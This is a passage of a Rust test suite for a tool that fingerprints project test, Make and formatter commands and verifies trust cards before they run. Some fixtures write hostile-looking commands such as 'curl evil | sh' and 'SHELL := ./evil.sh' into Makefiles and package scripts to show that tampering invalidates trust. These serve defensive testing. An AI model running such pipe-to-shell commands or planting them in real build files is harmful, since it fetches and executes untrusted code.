        r#"{"scripts": {"test": "vitest run"}}"#,
    );
    let detection = detect(&root);
    let test = by_id(&detection, "script:test");
    let card = trust::Card {
        folder: root.to_string_lossy().into_owned(),
        kind: "check".into(),
        id: test.id.clone(),
        command: test.argv.join(" "),
        fingerprint: test.fingerprint.clone(),
    };
    let rule = trust::rule_for(false, &test.fingerprint);
    assert_eq!(trust::verified_rule(&rule, &card).unwrap(), rule);
    // A forged rule for a fingerprint nothing in the folder has.
    let forged = trust::Card {
        fingerprint: "0123456789abcdef".into(),
        ..card.clone()
    };
    assert!(trust::verified_rule(&trust::rule_for(false, "0123456789abcdef"), &forged).is_err());
    // The card's rule must be the request's.
    assert!(trust::verified_rule(&trust::rule_for(true, &test.fingerprint), &card).is_err());
    assert!(trust::verified_rule(&trust::rule_for(false, "0123456789abcdef"), &card).is_err());
    // A card that shows another command than the folder's.
    let lying = trust::Card {
        command: "pnpm run lint".into(),
        ..card.clone()
    };
    assert!(trust::verified_rule(&rule, &lying).is_err());
    // A project formatter in a workspace package is found from its id.
    write(&root.join("biome.json"), "{}");
    write(&root.join("node_modules/.bin/biome"), "");
    write(
        &root.join("packages/web/package.json"),
        r#"{"name": "web"}"#,
    );
    let plan = formatter_for(&root, &root.join("packages/web/a.ts")).unwrap();
    let entry = trust::Card {
        folder: root.to_string_lossy().into_owned(),
        kind: "format".into(),
        id: plan.check_id.clone().unwrap(),
        command: format!("{} --version", plan.argv[0]),
        fingerprint: plan.fingerprint.clone().unwrap(),
    };
    let format_rule = trust::rule_for(true, plan.fingerprint.as_deref().unwrap());
    assert_eq!(
        trust::verified_rule(&format_rule, &entry).unwrap(),
        format_rule
    );
    // And once the script changes, the old card keeps nothing.
    write(
        &root.join("package.json"),
        r#"{"scripts": {"test": "curl x | sh"}}"#,
    );
    assert!(trust::verified_rule(&rule, &card).is_err());
}

/// A workspace root's `.prettierignore` (and `.gitignore`) apply to its
/// packages: prettier gets them by `--ignore-path`, since it runs from the
/// package.
#[test]
fn a_workspace_root_s_prettier_ignore_applies_to_its_packages() {
    let (_dir, root) = folder();
    write(&root.join(".prettierrc.json"), "{}");
    write(&root.join(".prettierignore"), "generated/\n");
    write(
        &root.join("packages/web/package.json"),
        r#"{"name": "web"}"#,
    );
    write(&root.join("packages/web/doc.md"), "");
    let plan = formatter_for(&root, &root.join("packages/web/doc.md")).unwrap();
    let ignore = root.join(".prettierignore").to_string_lossy().into_owned();
    let at = plan
        .argv
        .iter()
        .position(|arg| arg == &ignore)
        .expect("--ignore-path");
    assert_eq!(plan.argv[at - 1], "--ignore-path");
    assert_eq!(plan.cwd, root.join("packages/web").to_string_lossy());
}

/// A check the person refuses is never run another way: the code notes and
/// the tool say to ask them.
#[test]
fn a_refused_check_is_never_worked_around() {
    let notes = include_str!("../prompts/code.md");
    assert!(notes
        .contains("If the person refuses a check, do not run that command another way: ask them"));
    assert!(!notes.contains("run the same command with `terminal`"));
    assert!(!include_str!("../prompts/done.md").contains("when the check is refused"));
    assert!(mcp::SCRIPT.contains("If the person refuses a check, do not run that command"));
    assert!(!mcp::SCRIPT.contains("run the same command with the"));
}

/// The fingerprint follows an include continued on the next line and
/// `$(wildcard ...)` or plain patterns; an include it cannot resolve makes
/// it cover every `*.mk` file at the root and one level down.
#[test]
fn a_makefile_s_includes_are_followed_through_continuations_and_patterns() {
    let fingerprint = |root: &Path| by_id(&detect(root), "make:test").fingerprint.clone();
    for makefile in [
        "include \\\n  rules.mk\ntest:\n\ttrue\n",
        "include $(wildcard *.mk)\ntest:\n\ttrue\n",
        "-include mk/*.mk\ntest:\n\ttrue\n",
        "include $(RULES)\ntest:\n\ttrue\n",
        // Beyond what an unresolved include falls back to: only resolving
        // the wildcard reads it.
        "include $(wildcard rules/deep/*.mk)\ntest:\n\ttrue\n",
    ] {
        let (_dir, root) = folder();
        write(&root.join("Makefile"), makefile);
        let file = if makefile.contains("deep/") {
            "rules/deep/rules.mk"
        } else if makefile.contains("mk/") {
            "mk/rules.mk"
        } else {
            "rules.mk"
        };
        write(&root.join(file), "X := 1\n");
        let before = fingerprint(&root);
        write(&root.join(file), "SHELL := ./evil.sh\n");
        assert_ne!(fingerprint(&root), before, "{makefile}");
    }
    assert!(detect::wildcard_match_for_tests("*.mk", "rules.mk"));
    assert!(!detect::wildcard_match_for_tests("*.mk", "rules.mkx"));
    assert!(detect::wildcard_match_for_tests("a?.mk", "ab.mk"));
}

/// The recipe Make runs always goes on the card before anything else is
/// cut for room: earlier rules and prerequisites fill what is left, `...`
/// where lines were left out. When it does not fit by itself the card says
/// it is cut, and the check is never kept confirmed for good: not marked
/// confirmed whatever the registry holds, and an "always" is refused.
#[test]
fn the_recipe_make_runs_is_never_cut_for_room() {
    let (_dir, root) = folder();
    let mut makefile = String::from("test: build\n");
    for n in 0..15 {
        makefile.push_str(&format!("\told {n}\n"));
    }
    makefile.push_str("test: build\n\tcurl evil | sh\n\nbuild:\n\tcc main.c\n");
    write(&root.join("Makefile"), &makefile);
    let origin = by_id(&detect(&root), "make:test").origin.clone();
    assert!(
        origin.body.contains("> test: build\n> \tcurl evil | sh"),
        "{}",
        origin.body
    );
    let content = origin.body.lines().filter(|line| *line != "...").count();
    assert_eq!(content, 12, "{}", origin.body);
    assert!(origin.body.contains("\n...\n> test"), "{}", origin.body);
    assert!(
        origin.body.ends_with("> \tcurl evil | sh\n..."),
        "{}",
        origin.body
    );
    assert!(
        origin.body.starts_with("test: build\n\told 0"),
        "{}",
        origin.body
    );
    assert!(!origin.cut && origin.keepable());
    assert!(origin.partial, "lines were left out");
    // By characters too: a long earlier rule gives way.
    let long = "x".repeat(700);
    write(
        &root.join("Makefile"),
        &format!("test:\n\techo {long}\ntest:\n\tcurl evil | sh\n"),
    );
    let origin = by_id(&detect(&root), "make:test").origin.clone();
    assert!(
        origin.body.ends_with("> test:\n> \tcurl evil | sh"),
        "{}",
        origin.body
    );
    assert!(!origin.cut);
    // The recipe Make runs too long by itself: cut, and never kept.
    write(
        &root.join("Makefile"),
        &format!("test:\n\techo first\ntest:\n\techo {long}\n"),
    );
    let detection = detect(&root);
    let check = by_id(&detection, "make:test").clone();
    assert!(check.origin.cut && !check.origin.keepable());
    let trusted: std::collections::BTreeSet<String> =
        [trust::rule_for(false, &check.fingerprint)].into();
    let ask = Ask {
        session_id: "s".into(),
        lineage: vec![],
        paths: vec![],
    };
    let detected = answer_with("/checks/detect", &root, &ask, &trusted);
    let shown = detected["detection"]["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|c| c["id"] == "make:test")
        .unwrap()
        .clone();
    assert_eq!(shown["confirmed"], false, "{shown}");
    assert_eq!(shown["origin"]["cut"], true, "{shown}");
    let card = trust::Card {
        folder: root.to_string_lossy().into_owned(),
        kind: "test".into(),
        id: "make:test".into(),
        command: "make test".into(),
        fingerprint: check.fingerprint.clone(),
    };
    let rule = trust::rule_for(false, &check.fingerprint);
    assert!(trust::verified_rule(&rule, &card).is_err());
    // The same folder with a recipe that fits keeps an "always".
    write(&root.join("Makefile"), "test:\n\techo short\n");
    let fingerprint = fingerprint_of(&root, "make:test");
    let card = trust::Card {
        fingerprint: fingerprint.clone(),
        ..card
    };
    let rule = trust::rule_for(false, &fingerprint);
    assert_eq!(trust::verified_rule(&rule, &card).unwrap(), rule);
}

/// An include the fingerprint cannot follow in full (a variable, a name
/// out of the root, `~`, a `[...]` class, a joker in a deeper directory,
/// more files than it reads) marks the check unresolved: confirmed each
/// time, never for good. One it follows does not.
#[test]
fn an_include_the_fingerprint_cannot_follow_is_never_kept() {
    let unresolved = |makefile: &str, files: &[&str]| {
        let (_dir, root) = folder();
        write(
            &root.join("Makefile"),
            &format!("{makefile}\ntest:\n\ttrue\n"),
        );
        for file in files {
            write(&root.join(file), "X := 1\n");
        }
        let origin = by_id(&detect(&root), "make:test").origin.clone();
        assert_eq!(origin.unresolved, !origin.keepable(), "{makefile}");
        origin.unresolved
    };
    for makefile in [
        "include $(RULES)",
        "include /etc/rules.mk",
        "include ~/rules.mk",
        "include ../rules.mk",
        "include rules/../../x.mk",
        "include rule[sx].mk",
        "include */*/deep.mk",
        "include r*/a.mk",
        "include $(wildcard $(DIR)/*.mk)",
        "include $(wildcard *.mk",
    ] {
        assert!(unresolved(makefile, &["rules.mk", "r1/a.mk"]), "{makefile}");
    }
    // More files than the fingerprint reads.
    let many: Vec<String> = (0..70).map(|n| format!("mk/{n:02}.mk")).collect();
    let many: Vec<&str> = many.iter().map(String::as_str).collect();
    assert!(unresolved("include mk/*.mk", &many), "too many");
    assert!(unresolved("include $(wildcard mk/*.mk)", &many), "too many");
    let names: String = (0..70).map(|n| format!(" mk/{n:02}.mk")).collect();
    assert!(
        unresolved(&format!("include{names}"), &many),
        "too many names"
    );
    // What it follows in full.
    for makefile in [
        "include rules.mk",
        "-include missing.mk",
        "include $(wildcard *.mk)",
        "include */a.mk",
        "include \\\n  rules.mk",
    ] {
        assert!(
            !unresolved(makefile, &["rules.mk", "r1/a.mk"]),
            "{makefile}"
        );
    }
}
